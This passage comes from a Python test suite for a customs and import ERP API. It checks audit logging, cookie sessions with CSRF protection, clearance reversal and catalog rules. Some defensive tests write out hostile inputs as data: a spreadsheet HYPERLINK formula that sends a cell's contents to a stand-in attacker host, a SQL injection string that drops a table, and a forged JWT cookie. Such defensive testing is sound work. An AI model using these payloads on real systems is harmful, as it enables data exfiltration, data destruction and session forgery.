chk("V13", "EN ALMACÉN exige fecha (400); en ATE. TOTAL no se anulan pagos/gastos/DAMs (403)", (sin_fecha, est, dp, dg, dd) == (400, "ATE. TOTAL", 403, 403, 403), f"sin_fecha={sin_fecha} estado={est} pago={dp} gasto={dg} dam={dd}")

m = mk_maestro("F-N7"); d = mk_dam(m, "DAM-N7", "ROJO")
gt = mk_gasto(d, c_trib.id_concepto, 10, doc_n="T-N7"); gp = mk_gasto(d, c_perc.id_concepto, 10, doc_n="P-N7")
r = c.put(f"/maestros/{m}", json={"tipo_valor": "GARANTIZADO"}, headers=H["logi"])
chk("V13b", "No se cambia DEFINITIVO->GARANTIZADO con DAMs en trámite (400)", r.status_code == 400, f"{r.status_code} {det(r)}")
r = c.post("/maestros/", json={"numero_factura": "F-N7b", "estado_documentario": "ATE. TOTAL", "estado_levante": "CON LEVANTE"}, headers=H["logi"])
chk("V13c", "Crear maestro ignora estado_documentario/estado_levante del cliente", r.status_code == 200 and r.json()["estado_documentario"] == "SIN NUMERAR" and r.json()["estado_levante"] == "SIN LEVANTE", f"{r.status_code} {r.json().get('estado_documentario')}/{r.json().get('estado_levante')}")

# V17: fórmulas en Excel
m = mk_maestro("F-N9"); d = mk_dam(m, "DAM-N9")
c.post("/gastos/", json={"id_dam": d, "id_concepto": c_otro.id_concepto, "id_proveedor": prov.id_proveedor, "id_tipo_doc": doc.id_tipo_doc, "monto_original": "1",
                         "observaciones": '=HYPERLINK("http://atacante.test/?d="&A1,"Ver")'}, headers=H["logi"])
import openpyxl
r = c.get("/gastos/exportar", params={"search": num_dam("DAM-N9")}, headers=H["audi"])
wb = openpyxl.load_workbook(io.BytesIO(r.content)); tipos = []; guiones_ok = True
for ws in wb.worksheets:
    for row in ws.iter_rows():
        for cell in row:
            if isinstance(cell.value, str) and "HYPERLINK" in cell.value:
                tipos.append(cell.data_type)
            if cell.value == "'-":
                guiones_ok = False
chk("V17", "Texto con '=' se exporta como texto, no fórmula", tipos and all(t == "s" for t in tipos) and guiones_ok, f"tipos={tipos} marcadores '-' intactos={guiones_ok}")

# V18: tiempo de login
limiter.enabled = False
def t(u):
    s = time.perf_counter(); c.post("/login", data={"username": u, "password": "mala"}); return time.perf_counter() - s
te = sum(t("admin") for _ in range(4)) / 4; tn = sum(t("noexiste") for _ in range(4)) / 4
limiter.enabled = True
chk("V18", "Login tarda lo mismo exista o no el usuario", 0.5 < (tn / te) < 2, f"existe={te*1000:.0f} ms / no existe={tn*1000:.0f} ms")

# V20: política de usuarios
w = c.post("/usuarios/", json={"id_rol": 1, "username": "nuevo1", "email": "no-es-email", "password": "1"}, headers=H["admin"]).status_code
x = c.post("/usuarios/", json={"id_rol": 9, "username": "nuevo2", "email": "a@b.pe", "password": "ClaveSegura123"}, headers=H["admin"]).status_code
y = c.post("/usuarios/", json={"id_rol": 3, "username": "teso2", "email": "Teso2@Empresa.PE", "password": "ClaveSegura123"}, headers=H["admin"])
chk("V20", "Clave débil/email inválido/rol inexistente -> 422; usuario válido -> 200", (w, x, y.status_code) == (422, 422, 200), f"{w}/{x}/{y.status_code} email={y.json().get('email')}")

# V21: docs
chk("V21", "Swagger y OpenAPI ocultos por defecto", (c.get("/docs").status_code, c.get("/openapi.json").status_code) == (404, 404), f"{c.get('/docs').status_code}/{c.get('/openapi.json').status_code}")

# V15: fuga de errores
from services.errores import error_interno
from sqlalchemy.exc import IntegrityError
e1 = error_interno("Error al crear gasto", Exception('relation "registro_gastos" SELECT secret_col'))
e2 = error_interno("Error al crear gasto", IntegrityError("INSERT INTO registro_gastos", {}, Exception("fk_violation detail")))
chk("V15", "Errores internos no exponen SQL; devuelven código de referencia", "SELECT" not in e1.detail and "INSERT" not in e2.detail and "referencia" in e2.detail, f"{e2.detail}")

# TC oficial
hoy = str(datetime.date.today())
a = c.put("/tipo-cambio/", json={"fecha": hoy, "precio_compra": 3.70, "precio_venta": 3.71}, headers=H["logi"]).status_code
b = c.put("/tipo-cambio/", json={"fecha": hoy, "precio_compra": 3.80, "precio_venta": 3.71}, headers=H["teso"]).status_code
cc = c.put("/tipo-cambio/", json={"fecha": hoy, "precio_compra": 3.70, "precio_venta": 3.7125}, headers=H["teso"])
g_ = c.get(f"/tipo-cambio/{hoy}", headers=H["audi"])
chk("TC1", "TC oficial: Logística 403, compra>venta 400, Tesorería registra (4 decimales) y todos leen", (a, b, cc.status_code, g_.status_code) == (403, 400, 200, 200) and str(g_.json()["precio_venta"]).startswith("3.7125"), f"{a}/{b}/{cc.status_code}/{g_.status_code} venta={g_.json().get('precio_venta')}")
m = mk_maestro("F-TC"); d = mk_dam(m, "DAM-TC"); g = mk_gasto(d, c_otro.id_concepto, 100, "USD"); v = mk_voucher(1000, "PEN", num="OP-TC")
ok = pagar2(g, v["id_voucher"], "371.25", "PEN", "3.7125").status_code
db.expire_all(); log = db.query(models.AuditLog).filter(models.AuditLog.accion.like("%TIPO CAMBIO%")).count()
chk("TC2", "Pago al TC oficial aceptado; cambios de TC auditados", ok == 200 and log >= 1, f"pago={ok} logs_tc={log}")

# ==========================================
# 3b. FASE 3: BITÁCORA AUTOMÁTICA Y SESIÓN POR COOKIE
# ==========================================

print("\n=========== E) FASE 3: BITÁCORA AUTOMÁTICA ===========")
import json as _json
def logs(tabla=None, id_reg=None, accion=None, who="audi"):
    p = {"limit": 500}
    if tabla: p["tabla"] = tabla
    if id_reg is not None: p["id_registro"] = id_reg
    if accion: p["accion"] = accion
    r = c.get("/auditoria/", params=p, headers=H[who])
    return r.status_code, (r.json() if r.status_code == 200 else [])

m = mk_maestro("F-B1")
c.put(f"/maestros/{m}", json={"n_cont_fisico": "CONT-AAA"}, headers=H["logi"])
st, ev = logs("maestro_importaciones", m)
mod = [e for e in ev if e["accion"] == "MODIFICACION Contenedor" and "n_cont_fisico" in _json.loads(e["detalles"]).get("cambios", {})]
alta = [e for e in ev if e["accion"] == "ALTA Contenedor"]
chk("B1", "Alta y modificación de contenedor registradas con autor, IP, ruta y antes/después",
    st == 200 and alta and mod and mod[0]["nombre_usuario"] == "logi" and _json.loads(mod[0]["detalles"])["cambios"]["n_cont_fisico"] == [None, "CONT-AAA"] and mod[0]["endpoint"].startswith("PUT /maestros"),
    f"{st} altas={len(alta)} mods={len(mod)} -> {mod[0]['nombre_usuario'] if mod else ''} {mod[0]['endpoint'] if mod else ''} {_json.loads(mod[0]['detalles'])['cambios'] if mod else ''}")

b = c.post("/bancos/", json={"nombre": "BANCO B2"}, headers=H["teso"]).json()["id_banco"]
c.put(f"/bancos/{b}", json={"nombre": "BANCO B2 RENOMBRADO"}, headers=H["teso"])
c.request("DELETE", f"/bancos/{b}", headers=H["teso"])
st, ev = logs("cat_bancos", b)
chk("B2", "Catálogos: alta, renombre y desactivación lógica quedan trazados", st == 200 and len(ev) >= 3 and any("estado_registro" in e["detalles"] for e in ev), f"{len(ev)} eventos: {[e['accion'] for e in ev]}")

d = mk_dam(m, "DAM-B3"); g = mk_gasto(d, c_otro.id_concepto, 100, doc_n="B3-1"); v = mk_voucher(500, num="OP-B3")
p = pagar2(g, v["id_voucher"], 100).json()
st, ev = logs("vouchers_bancarios", v["id_voucher"])
saldo_ev = [e for e in ev if "saldo_disponible" in _json.loads(e["detalles"]).get("cambios", {})]
chk("B3", "Pago: el descuento del voucher queda trazado (500 -> 400) firmado por Tesorería",
    saldo_ev and _json.loads(saldo_ev[0]["detalles"])["cambios"]["saldo_disponible"] == ["500.00", "400.00"] and saldo_ev[0]["nombre_usuario"] == "teso",
    f"{[_json.loads(e['detalles'])['cambios'] for e in saldo_ev]}")
c.request("DELETE", f"/pagos/{p['id_pago']}", json={"motivo": "prueba de bitacora"}, headers=H["teso"])
st, ev = logs("registro_pagos", p["id_pago"])
chk("B4", "Anulación de pago: BAJA con snapshot de valores previos", any(e["accion"] == "BAJA Pago" and "valores_previos" in e["detalles"] for e in ev), f"{[e['accion'] for e in ev]}")

r = c.post("/usuarios/", json={"id_rol": 2, "username": "logi_b5", "email": "b5@empresa.pe", "password": "ClaveSegura123"}, headers=H["admin"])
st, ev = logs("usuarios", r.json()["id_usuario"], who="admin")
chk("B5", "Alta de usuario auditada sin exponer el hash de la contraseña", ev and "$2b$" not in ev[0]["detalles"] and '"hashed_password": "***"' in ev[0]["detalles"], ev[0]["detalles"][:140] if ev else "sin eventos")

# Un rollback no debe dejar rastro de un cambio que nunca ocurrió
antes = len(logs("vouchers_bancarios")[1])
r = pagar2(g, v["id_voucher"], "99999")  # sobrepago -> 400 tras haber descontado en memoria
despues = len(logs("vouchers_bancarios")[1])
chk("B6", "Operación rechazada (rollback) no deja eventos huérfanos en la bitácora", r.status_code == 400 and antes == despues, f"{r.status_code} eventos voucher {antes} -> {despues}")

st1, _ = logs(who="logi"); st2, _ = logs(who="teso")
r = c.get("/auditoria/", params={"tabla": "x'; DROP TABLE audit_logs;--"}, headers=H["audi"])
chk("B7", "Bitácora: solo Admin/Auditor la leen; filtro de tabla validado", (st1, st2, r.status_code) == (403, 403, 400), f"logi={st1} teso={st2} tabla_maliciosa={r.status_code}")


print("\n=========== F) FASE 3: SESIÓN POR COOKIE httpOnly + CSRF ===========")
from fastapi.testclient import TestClient as _TC
from dependencies import limiter as _lim
_lim.enabled = False
nav = _TC(main.app)  # cliente "navegador": conserva cookies entre peticiones
r = nav.post("/login", data={"username": "teso", "password": "Clave123!"})
set_cookie = r.headers.get("set-cookie", "")
chk("S1", "Login del navegador: token SOLO en cookie httpOnly+SameSite=Strict; el cuerpo no trae el JWT",
    r.status_code == 200 and "access_token" not in r.json() and r.json()["usuario"]["id_rol"] == 3
    and "erp_session=" in set_cookie and "httponly" in set_cookie.lower() and "samesite=strict" in set_cookie.lower(),
    f"{r.status_code} body={list(r.json().keys())} cookie_flags={[p.strip() for p in set_cookie.split(';')[1:]]}")

r = nav.get("/me")
chk("S2", "/me valida la sesión por cookie", r.status_code == 200 and r.json()["username"] == "teso", f"{r.status_code} {r.json()}")

b_sin = nav.post("/bancos/", json={"nombre": "BANCO CSRF"})
b_con = nav.post("/bancos/", json={"nombre": "BANCO CSRF OK"}, headers={"X-Requested-With": "XMLHttpRequest"})
chk("S3", "CSRF: escritura con cookie y sin X-Requested-With -> 403; con el header -> 200", (b_sin.status_code, b_con.status_code) == (403, 200), f"{b_sin.status_code}/{b_con.status_code}")

st, ev = logs("cat_bancos", b_con.json()["id_banco"])
chk("S4", "Escrituras por cookie quedan firmadas en la bitácora", ev and ev[0]["nombre_usuario"] == "teso", f"{ev[0]['nombre_usuario'] if ev else None}")

nav.post("/logout", headers={"X-Requested-With": "XMLHttpRequest"})
r = nav.get("/me")
chk("S5", "Logout elimina la cookie: /me -> 401", r.status_code == 401, f"{r.status_code}")

anon = _TC(main.app)
r = anon.get("/gastos/")
chk("S6", "Sin cookie ni Bearer -> 401", r.status_code == 401, f"{r.status_code} {det(r)}")

r = anon.post("/login", data={"username": "teso", "password": "Clave123!"}, headers={"X-Auth-Mode": "bearer"})
tok = r.json().get("access_token")
r2 = anon.get("/me", headers={"Authorization": f"Bearer {tok}"})
chk("S7", "Modo script (X-Auth-Mode: bearer) entrega token y funciona como Bearer (scripts/cargar_plantillas.py)", bool(tok) and r2.status_code == 200, f"token={'sí' if tok else 'no'} /me={r2.status_code}")

forjada = _TC(main.app); forjada.cookies.set("erp_session", "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJhZG1pbiJ9.firma-falsa")
r = forjada.get("/me")
chk("S8", "Cookie con JWT falsificado -> 401", r.status_code == 401, f"{r.status_code}")
_lim.enabled = True


# ==========================================
# 3c. REVERSIÓN AUTOMÁTICA DE LEVANTE
# ==========================================

print("\n=========== G) REVERSIÓN AUTOMÁTICA DE LEVANTE (caso GF-26522 / GF-26222) ===========")
_c_omc = db.query(models.CatConceptoPago).filter_by(nombre="OMC").first()
if not _c_omc:
    _c_omc = models.CatConceptoPago(nombre="OMC", clase_aduanera="OMC"); db.add(_c_omc); db.commit()

def maestro_estado(idm):
    db.expire_all(); mm = db.get(models.MaestroImportacion, idm); return mm.estado_documentario, mm.fecha_levante_maestro

def contenedor_con_omc_pendiente(factura, sufijo):
    """Contenedor DEFINITIVO, canal ROJO, proforma pagada, aforo con observación, OMC registrada y pendiente."""
    idm = mk_maestro(factura); idd = mk_dam(idm, f"DAM-{sufijo}", "ROJO")
    gt = mk_gasto(idd, c_trib.id_concepto, 50, doc_n=f"T-{sufijo}"); gp = mk_gasto(idd, c_perc.id_concepto, 5, doc_n=f"P-{sufijo}")
    vv = mk_voucher(55, num=f"OP-PROF-{sufijo}")
    pagar2(gt, vv["id_voucher"], 50); pagar2(gp, vv["id_voucher"], 5)
    for e in ["OBSERVADA / NOTIFICADA", "EN REVISIÓN"]:
        c.put(f"/dams/{idd}", json={"estado_dam": e}, headers=H["logi"])
    go = mk_gasto(idd, _c_omc.id_concepto, 300, doc_n=f"OMC-{sufijo}")
    return idm, idd, go, gt

m1, d1, omc1, trib1 = contenedor_con_omc_pendiente("GF-26522", "26522")
m2, d2, omc2, trib2 = contenedor_con_omc_pendiente("GF-26222", "26222")
chk("G0", "Ambos contenedores quedan a un pago de la OMC", dam(d1).estado_dam == dam(d2).estado_dam == "PENDIENTE PAGO OMC", f"{dam(d1).estado_dam} / {dam(d2).estado_dam}")

v_omc = mk_voucher(300, num="OP-OMC-UNICO")
# ERROR DE DIGITACIÓN: el pago era del GF-26522 pero se registra en el GF-26222
p_err = pagar2(omc2, v_omc["id_voucher"], 300).json()
chk("G1", "Pago registrado por error en GF-26222 -> el sistema le da levante (estado indebido)", dam(d2).estado_dam == "CON LEVANTE", f"GF-26222 DAM={dam(d2).estado_dam} contenedor={maestro_estado(m2)}")

r = c.request("DELETE", f"/pagos/{p_err['id_pago']}", json={"motivo": "Pago registrado en contenedor equivocado (era GF-26522)"}, headers=H["teso"])
rev = r.json().get("reversion_dam") if r.status_code == 200 else None
est2, fecha2 = maestro_estado(m2)
chk("G2", "Al anular el pago, GF-26222 vuelve a PENDIENTE PAGO OMC, pierde la fecha de levante y el contenedor recalcula",
    r.status_code == 200 and dam(d2).estado_dam == "PENDIENTE PAGO OMC" and dam(d2).fecha_levante is None and est2 != "CON LEVANTE (PEND. INGRESO)" and fecha2 is None,
    f"{r.status_code} DAM={dam(d2).estado_dam} fecha_levante={dam(d2).fecha_levante} contenedor={est2} fecha_cont={fecha2}")
chk("G3", "La respuesta informa la reversión (para el aviso en pantalla)", bool(rev) and rev["contenedor"] == "GF-26222" and rev["estado_nuevo"] == "PENDIENTE PAGO OMC", f"{rev}")
db.expire_all(); lg = db.query(models.AuditLog).filter_by(accion="REVERSION AUTOMATICA DAM").order_by(models.AuditLog.id_log.desc()).first()
chk("G4", "Bitácora: evento 'REVERSION AUTOMATICA DAM' con contenedor, motivo y usuario", lg is not None and "GF-26222" in lg.detalles and lg.id_usuario == users["teso"], lg.detalles if lg else "sin evento")
chk("G5", "El voucher recuperó el dinero", voucher(v_omc["id_voucher"]).saldo_disponible == Decimal("300.00"), f"saldo={voucher(v_omc['id_voucher']).saldo_disponible}")

p_ok = pagar2(omc1, v_omc["id_voucher"], 300)
chk("G6", "Pago registrado en el contenedor correcto GF-26522 -> levante correcto; GF-26222 sigue pendiente",
    p_ok.status_code == 200 and dam(d1).estado_dam == "CON LEVANTE" and dam(d2).estado_dam == "PENDIENTE PAGO OMC", f"GF-26522={dam(d1).estado_dam} GF-26222={dam(d2).estado_dam}")

# Proforma: DAM con diligencias manuales -> Tesorería no puede anular; Admin sí (y revierte)
p_trib2 = db.query(models.RegistroPago).filter_by(id_gasto=trib2, estado_registro="ACTIVO").first()
a = c.request("DELETE", f"/pagos/{p_trib2.id_pago}", json={"motivo": "prueba proforma con diligencias"}, headers=H["teso"])
b = c.request("DELETE", f"/pagos/{p_trib2.id_pago}", json={"motivo": "admin autoriza corregir proforma"}, headers=H["admin"])
chk("G7", "Proforma de DAM con diligencias manuales: Tesorería 403; Admin 200 y la DAM vuelve a PENDIENTE PAGO PROFORMA",
    (a.status_code, b.status_code) == (403, 200) and dam(d2).estado_dam == "PENDIENTE PAGO PROFORMA", f"{a.status_code}/{b.status_code} DAM={dam(d2).estado_dam}")

# Canal VERDE: el levante lo dio el pago -> Tesorería puede anular y la DAM revierte
m3 = mk_maestro("GF-VERDE"); d3 = mk_dam(m3, "DAM-VERDE", "VERDE")
gt3 = mk_gasto(d3, c_trib.id_concepto, 20, doc_n="T-VERDE"); gp3 = mk_gasto(d3, c_perc.id_concepto, 2, doc_n="P-VERDE"); v3 = mk_voucher(22, num="OP-VERDE")
pt3 = pagar2(gt3, v3["id_voucher"], 20).json(); pagar2(gp3, v3["id_voucher"], 2)
antes = dam(d3).estado_dam
r = c.request("DELETE", f"/pagos/{pt3['id_pago']}", json={"motivo": "tributo registrado en contenedor errado"}, headers=H["teso"])
chk("G8", "Canal VERDE: anular tributo quita el levante automático (CON LEVANTE -> PENDIENTE PAGO PROFORMA)", antes == "CON LEVANTE" and r.status_code == 200 and dam(d3).estado_dam == "PENDIENTE PAGO PROFORMA", f"{antes} -> {dam(d3).estado_dam}")

# Bug corregido: con 2 gastos de tributos, pagar solo 1 NO debe dar levante
m4 = mk_maestro("GF-DOBLE"); d4 = mk_dam(m4, "DAM-DOBLE", "VERDE")
ta = mk_gasto(d4, c_trib.id_concepto, 10, doc_n="T-A"); tb = mk_gasto(d4, c_trib.id_concepto, 10, doc_n="T-B"); pp = mk_gasto(d4, c_perc.id_concepto, 1, doc_n="P-AB")
v4 = mk_voucher(21, num="OP-DOBLE"); pagar2(ta, v4["id_voucher"], 10); pagar2(pp, v4["id_voucher"], 1)
e_parcial = dam(d4).estado_dam
pagar2(tb, v4["id_voucher"], 10)
chk("G9", "Dos gastos de tributos: con uno solo pagado NO hay levante; con ambos sí", e_parcial == "PENDIENTE PAGO PROFORMA" and dam(d4).estado_dam == "CON LEVANTE", f"1 pagado={e_parcial} / 2 pagados={dam(d4).estado_dam}")


# ==========================================
# H) CLASE ADUANERA DEL CONCEPTO (el levante ya no depende del NOMBRE)
# ==========================================
print("\n=========== H) CLASE ADUANERA DEL CONCEPTO ===========")

def concepto(idc):
    db.expire_all(); return db.get(models.CatConceptoPago, idc)

def mk_concepto(nombre, clase=None, who="admin"):
    body = {"nombre": nombre}
    if clase is not None:
        body["clase_aduanera"] = clase
    return c.post("/conceptos/", json=body, headers=H[who])

# H1: al crear sin indicar la clase, el servidor la propone según el nombre (igual que antes de la migración)
r1 = mk_concepto("TRIBUTOS ADUANEROS H1"); r2 = mk_concepto("Percepción IGV H1"); r3 = mk_concepto("AJUSTE OMC H1"); r4 = mk_concepto("ALMACENAJE H1")
clases_h1 = [x.json().get("clase_aduanera") for x in (r1, r2, r3, r4)]
chk("H1", "Concepto creado sin clase: se propone según el nombre", clases_h1 == ["TRIBUTO", "PERCEPCION", "OMC", "NINGUNA"], f"{clases_h1}")

# H2: la clase enviada manda sobre el nombre, y un valor inválido se rechaza
r_ok = mk_concepto("DERECHOS SUNAT H2", "TRIBUTO"); r_no = mk_concepto("TRIBUTOS MUNICIPALES H2", "NINGUNA"); r_mal = mk_concepto("CONCEPTO H2", "TRIBUTOS")
chk("H2", "La clase explícita manda sobre el nombre; un valor fuera de catálogo se rechaza (422)",
    r_ok.json().get("clase_aduanera") == "TRIBUTO" and r_no.json().get("clase_aduanera") == "NINGUNA" and r_mal.status_code == 422,
    f"{r_ok.json().get('clase_aduanera')} / {r_no.json().get('clase_aduanera')} / {r_mal.status_code}")
id_trib_h = r_ok.json()["id_concepto"]; id_falso_h = r_no.json()["id_concepto"]
id_perc_h = mk_concepto("ADELANTO IGV H2", "PERCEPCION").json()["id_concepto"]

# H3: conceptos cuyo NOMBRE no dice "tributo" ni "percepción" pero cuya CLASE sí -> dan levante al pagarse
mh = mk_maestro("F-H3"); dh = mk_dam(mh, "DAM-H3", "VERDE")
gth = mk_gasto(dh, id_trib_h, 40, doc_n="T-H3"); gph = mk_gasto(dh, id_perc_h, 4, doc_n="P-H3")
e_reg = dam(dh).estado_dam
vh = mk_voucher(44, num="OP-H3")
pagar2(gth, vh["id_voucher"], 40); pagar2(gph, vh["id_voucher"], 4)
chk("H3", "La proforma se reconoce por la CLASE del concepto, no por su nombre", e_reg == "PENDIENTE PAGO PROFORMA" and dam(dh).estado_dam == "CON LEVANTE", f"registro={e_reg} pago={dam(dh).estado_dam}")

# H4: un concepto llamado "TRIBUTOS..." pero de clase NINGUNA no activa la proforma
mh4 = mk_maestro("F-H4"); dh4 = mk_dam(mh4, "DAM-H4", "VERDE")
mk_gasto(dh4, id_falso_h, 10, doc_n="X-H4"); mk_gasto(dh4, id_perc_h, 1, doc_n="P-H4")
chk("H4", "Un nombre con la palabra TRIBUTOS y clase NINGUNA no activa la proforma", dam(dh4).estado_dam == "NUMERADA / EN EVALUACIÓN", f"{dam(dh4).estado_dam}")

# H5: renombrar un concepto NO cambia su clase ni el levante de las DAMs que lo usan
mh5 = mk_maestro("F-H5"); dh5 = mk_dam(mh5, "DAM-H5", "VERDE")
gt5 = mk_gasto(dh5, id_trib_h, 30, doc_n="T-H5"); gp5 = mk_gasto(dh5, id_perc_h, 3, doc_n="P-H5")
r_ren = c.put(f"/conceptos/{id_trib_h}", json={"nombre": "ARANCELES H5"}, headers=H["admin"])
r_nul = c.put(f"/conceptos/{id_trib_h}", json={"clase_aduanera": None}, headers=H["admin"])
v5 = mk_voucher(33, num="OP-H5"); pagar2(gt5, v5["id_voucher"], 30); pagar2(gp5, v5["id_voucher"], 3)
chk("H5", "Renombrar el concepto (o enviar la clase vacía) conserva la clase y el levante sigue funcionando",
    r_ren.status_code == 200 and r_nul.status_code == 200 and concepto(id_trib_h).nombre == "ARANCELES H5" and concepto(id_trib_h).clase_aduanera == "TRIBUTO" and dam(dh5).estado_dam == "CON LEVANTE",
    f"{r_ren.status_code}/{r_nul.status_code} clase={concepto(id_trib_h).clase_aduanera} dam={dam(dh5).estado_dam}")

# H6: cambiar la clase desde el catálogo; roles sin permiso no pueden
r_cam = c.put(f"/conceptos/{id_falso_h}", json={"clase_aduanera": "OMC"}, headers=H["logi"])
r_aud = c.put(f"/conceptos/{id_falso_h}", json={"clase_aduanera": "TRIBUTO"}, headers=H["audi"])
chk("H6", "Logística puede cambiar la clase; Auditoría no (403)", r_cam.status_code == 200 and concepto(id_falso_h).clase_aduanera == "OMC" and r_aud.status_code == 403, f"{r_cam.status_code} clase={concepto(id_falso_h).clase_aduanera} audi={r_aud.status_code}")

# H7: carga masiva por Excel, con y sin la columna clase_aduanera
def subir_conceptos(filas, columnas):
    libro = openpyxl.Workbook(); hoja = libro.active; hoja.append(columnas)
    for f in filas:
        hoja.append(f)
    buf = io.BytesIO(); libro.save(buf); buf.seek(0)
    return c.post("/admin/carga-masiva?catalogo=conceptos", files={"archivo": ("conceptos.xlsx", buf.getvalue(), "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet")}, headers=H["admin"])

r_sin = subir_conceptos([["TRIBUTOS H7", None, "FIJO_DESPACHO"], ["PERCEPCION OMC H7", None, "FIJO_DESPACHO"], ["MULTAS H7", None, "EXTRAORDINARIO"]], ["nombre_concepto", "descripcion", "tipo_gasto"])
r_con = subir_conceptos([["LIQUIDACION H7", None, "FIJO_DESPACHO", "omc"], ["ERRADO H7", None, "FIJO_DESPACHO", "TRIBUTOS"]], ["nombre_concepto", "descripcion", "tipo_gasto", "clase_aduanera"])
def clase_de(nombre):
    db.expire_all(); x = db.query(models.CatConceptoPago).filter_by(nombre=nombre).first(); return x.clase_aduanera if x else None
clases_h7 = [clase_de(n) for n in ("TRIBUTOS H7", "PERCEPCION OMC H7", "MULTAS H7", "LIQUIDACION H7", "ERRADO H7")]
chk("H7", "Excel sin la columna: clase según el nombre; con la columna: se respeta y un valor inválido se reporta sin insertar",
    r_sin.status_code == 200 and r_sin.json()["insertados"] == 3 and r_con.json()["insertados"] == 1 and r_con.json()["errores_count"] == 1
    and clases_h7 == ["TRIBUTO", "OMC", "NINGUNA", "OMC", None],
    f"sin={r_sin.json().get('insertados')} con={r_con.json().get('insertados')}/{r_con.json().get('errores_count')} clases={clases_h7}")

# H8: una fila con error en el Excel no debe borrar las filas buenas anteriores
r_dup = subir_conceptos([["BUENO UNO H8", None, "FIJO_DESPACHO"], ["TRIBUTOS H7", None, "FIJO_DESPACHO"], ["BUENO DOS H8", None, "FIJO_DESPACHO"]], ["nombre_concepto", "descripcion", "tipo_gasto"])
existen_h8 = [clase_de(n) is not None for n in ("BUENO UNO H8", "BUENO DOS H8")]
chk("H8", "Carga masiva: una fila duplicada se reporta y las demás filas SÍ quedan guardadas",
    r_dup.json().get("insertados") == 2 and r_dup.json().get("errores_count") == 1 and existen_h8 == [True, True],
    f"insertados={r_dup.json().get('insertados')} errores={r_dup.json().get('errores_count')} guardados={existen_h8}")


# ==========================================
# I) CATÁLOGOS ESTÁNDAR (rutas generadas por routers/catalogo_generico.py)
# ==========================================
print("\n=========== I) CATÁLOGOS ESTÁNDAR ===========")
r_b1 = c.post("/bancos/", json={"nombre": "BANCO I1"}, headers=H["teso"])
r_b2 = c.post("/bancos/", json={"nombre": "BANCO I1"}, headers=H["teso"])
r_b3 = c.post("/bancos/", json={"nombre": "BANCO I1B"}, headers=H["logi"])
chk("I1", "Bancos: Tesorería crea; nombre duplicado responde 400 con mensaje (antes 500); Logística 403",
    r_b1.status_code == 200 and r_b2.status_code == 400 and "ya está registrado" in det(r_b2) and r_b3.status_code == 403,
    f"{r_b1.status_code}/{r_b2.status_code} {det(r_b2)} / {r_b3.status_code}")

id_b = r_b1.json()["id_banco"]
r_baja = c.delete(f"/bancos/{id_b}", headers=H["teso"])
activos = [b["id_banco"] for b in c.get("/bancos/", headers=H["audi"]).json()]
todos = [b["id_banco"] for b in c.get("/bancos/?mostrar_inactivos=true", headers=H["audi"]).json()]
r_rest = c.put(f"/bancos/{id_b}/restaurar", headers=H["teso"])
chk("I2", "Baja lógica: mensaje, desaparece del listado de activos, aparece con mostrar_inactivos y se restaura",
    r_baja.json().get("mensaje") == "El banco 'BANCO I1' ha sido desactivado correctamente." and id_b not in activos and id_b in todos
    and r_rest.status_code == 200 and r_rest.json()["estado_registro"] == "ACTIVO",
    f"{r_baja.json()} activo={id_b in activos} todos={id_b in todos} restaurado={r_rest.json().get('estado_registro')}")

r_a1 = c.post("/almacenes/", json={"nombre": "ALMACEN I3"}, headers=H["logi"]); r_a2 = c.post("/almacenes/", json={"nombre": "ALMACEN I3B"}, headers=H["logi"])
r_a3 = c.put(f"/almacenes/{r_a2.json()['id_almacen']}", json={"nombre": "ALMACEN I3"}, headers=H["logi"])
r_a4 = c.put("/almacenes/999999", json={"nombre": "X"}, headers=H["logi"])
chk("I3", "Modificar con nombre ya usado responde 400 (antes 500); id inexistente 404 con mensaje propio",
    r_a3.status_code == 400 and r_a4.status_code == 404 and det(r_a4) == "Almacén no encontrado", f"{r_a3.status_code} {det(r_a3)} / {r_a4.status_code} {det(r_a4)}")

r_p = c.post("/proveedores/", json={"nombre": "PROVEEDOR I4", "ruc": "   "}, headers=H["logi"])
r_p2 = c.post("/proveedores/", json={"nombre": "PROVEEDOR I4B", "ruc": " 20100047218 "}, headers=H["logi"])
chk("I4", "Proveedores: RUC vacío se guarda como nulo y con espacios se recorta",
    r_p.json().get("ruc") is None and r_p2.json().get("ruc") == "20100047218", f"{r_p.json().get('ruc')!r} / {r_p2.json().get('ruc')!r}")

r_f1 = c.delete(f"/bancos/{banco.id_banco}/fisico", headers=H["admin"])
r_f2 = c.delete(f"/bancos/{id_b}/fisico", headers=H["teso"])
r_f3 = c.delete(f"/bancos/{id_b}/fisico", headers=H["admin"])
chk("I5", "Borrado físico: si el registro está en uso responde 400; solo SuperAdmin; un registro libre se elimina",
    r_f1.status_code == 400 and r_f2.status_code == 403 and r_f3.status_code == 200, f"{r_f1.status_code} {det(r_f1)} / {r_f2.status_code} / {r_f3.status_code}")


# ==========================================
# J) REGLA ÚNICA DE AMORTIZACIÓN (registrar, anular y reportes deben coincidir)
# ==========================================
print("\n=========== J) REGLA ÚNICA DE AMORTIZACIÓN ===========")
c.put("/tipo-cambio/", json={"fecha": str(datetime.date.today()), "precio_compra": "2.9900", "precio_venta": "3.0000"}, headers=H["teso"])
mj = mk_maestro("F-J1"); dj = mk_dam(mj, "DAM-J1"); gj = mk_gasto(dj, c_otro.id_concepto, "1.05", "USD", doc_n="J-1")
vj = mk_voucher(100, "PEN", num="OP-J1")
# Tres pagos de S/ 1.00 a TC 3.00 amortizan USD 0.33 cada uno (0.99): saldo USD 0.06 -> PARCIAL.
# Un cuarto pago igual supera el saldo y se rechaza por sobrepago.
r_j = [pagar2(gj, vj["id_voucher"], "1.00", "PEN", "3.00").status_code for _ in range(4)]
db.expire_all()
pagos_j = db.query(models.RegistroPago).filter_by(id_gasto=gj, estado_registro="ACTIVO").order_by(models.RegistroPago.id_pago).all()
# Un pago de S/ 0.03 (USD 0.01) deja 0.05: cierre automático con ajuste de centavos. Luego se anula ese pago:
# el ajuste se revierte y, con la regla única, el gasto vuelve a PARCIAL (antes la anulación lo daba por PAGADO).
r_extra = pagar2(gj, vj["id_voucher"], "0.03", "PEN", "3.00")
id_extra = r_extra.json().get("id_pago")
r_anul = c.request("DELETE", f"/pagos/{id_extra}", json={"motivo": "Prueba J1: anular pago chico"}, headers=H["teso"])
liq = c.get(f"/maestros/{mj}/liquidacion-gastos", headers=H["teso"])
saldo_liq = None
if liq.status_code == 200:
    for gg in liq.json().get("gastos", []):
        if gg.get("numero_documento") == "J-1":
            saldo_liq = gg.get("saldo_pendiente")
